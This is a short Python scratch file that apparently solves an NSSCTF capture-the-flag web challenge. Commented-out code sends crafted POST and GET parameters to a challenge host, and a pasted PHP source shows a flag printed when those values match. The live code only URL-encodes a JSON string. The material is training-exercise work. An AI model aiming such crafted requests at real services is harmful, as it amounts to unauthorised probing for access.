# import requests
# import urllib.parse

# post_ = {"id": "wllmNB "}
# get_data = {"json": {"x": "wllm"}}

# response = requests.post("http://node4.anna.nssctf.cn:26104/", data=post_, params=get_data)
# print(response.text)

# # <code><span style="color: #000000">
# # <span style="color: #0000BB">&lt;?php<br />highlight_file</span><span style="color: #007700">(</span><span style="color: #DD0000">'index.php'</span><span style="color: #007700">);<br />include(</span><span style="color: #DD0000">"flag.php"</span><span style="color: #007700">);<br /></span><span style="color: #0000BB">$id</span><span style="color: #007700">=</span><span style="color: #0000BB">$_POST</span><span style="color: #007700">[</span><span style="color: #DD0000">'id'</span><span style="color: #007700">];<br /></span><span style="color: #0000BB">$json</span><span style="color: #007700">=</span><span style="color: #0000BB">json_decode</span><span style="color: #007700">(</span><span style="color: #0000BB">$_GET</span><span style="color: #007700">[</span><span style="color: #DD0000">'json'</span><span style="color: #007700">],</span><span style="color: #0000BB">true</span><span style="color: #007700">);<br />if&nbsp;(</span><span style="color: #0000BB">$id</span><span style="color: #007700">==</span><span style="color: #DD0000">"wllmNB"</span><span style="color: #007700">&amp;&amp;</span><span style="color: #0000BB">$json</span><span style="color: #007700">[</span><span style="color: #DD0000">'x'</span><span style="color: #007700">]==</span><span style="color: #DD0000">"wllm"</span><span style="color: #007700">)<br />{echo&nbsp;</span><span style="color: #0000BB">$flag</span><span style="color: #007700">;}<br /></span><span style="color: #0000BB">?&gt;<br /></span>
# # </span>
# # </code>


import urllib.parse

s = '{"x": "wllm"}'
print(urllib.parse.quote(s))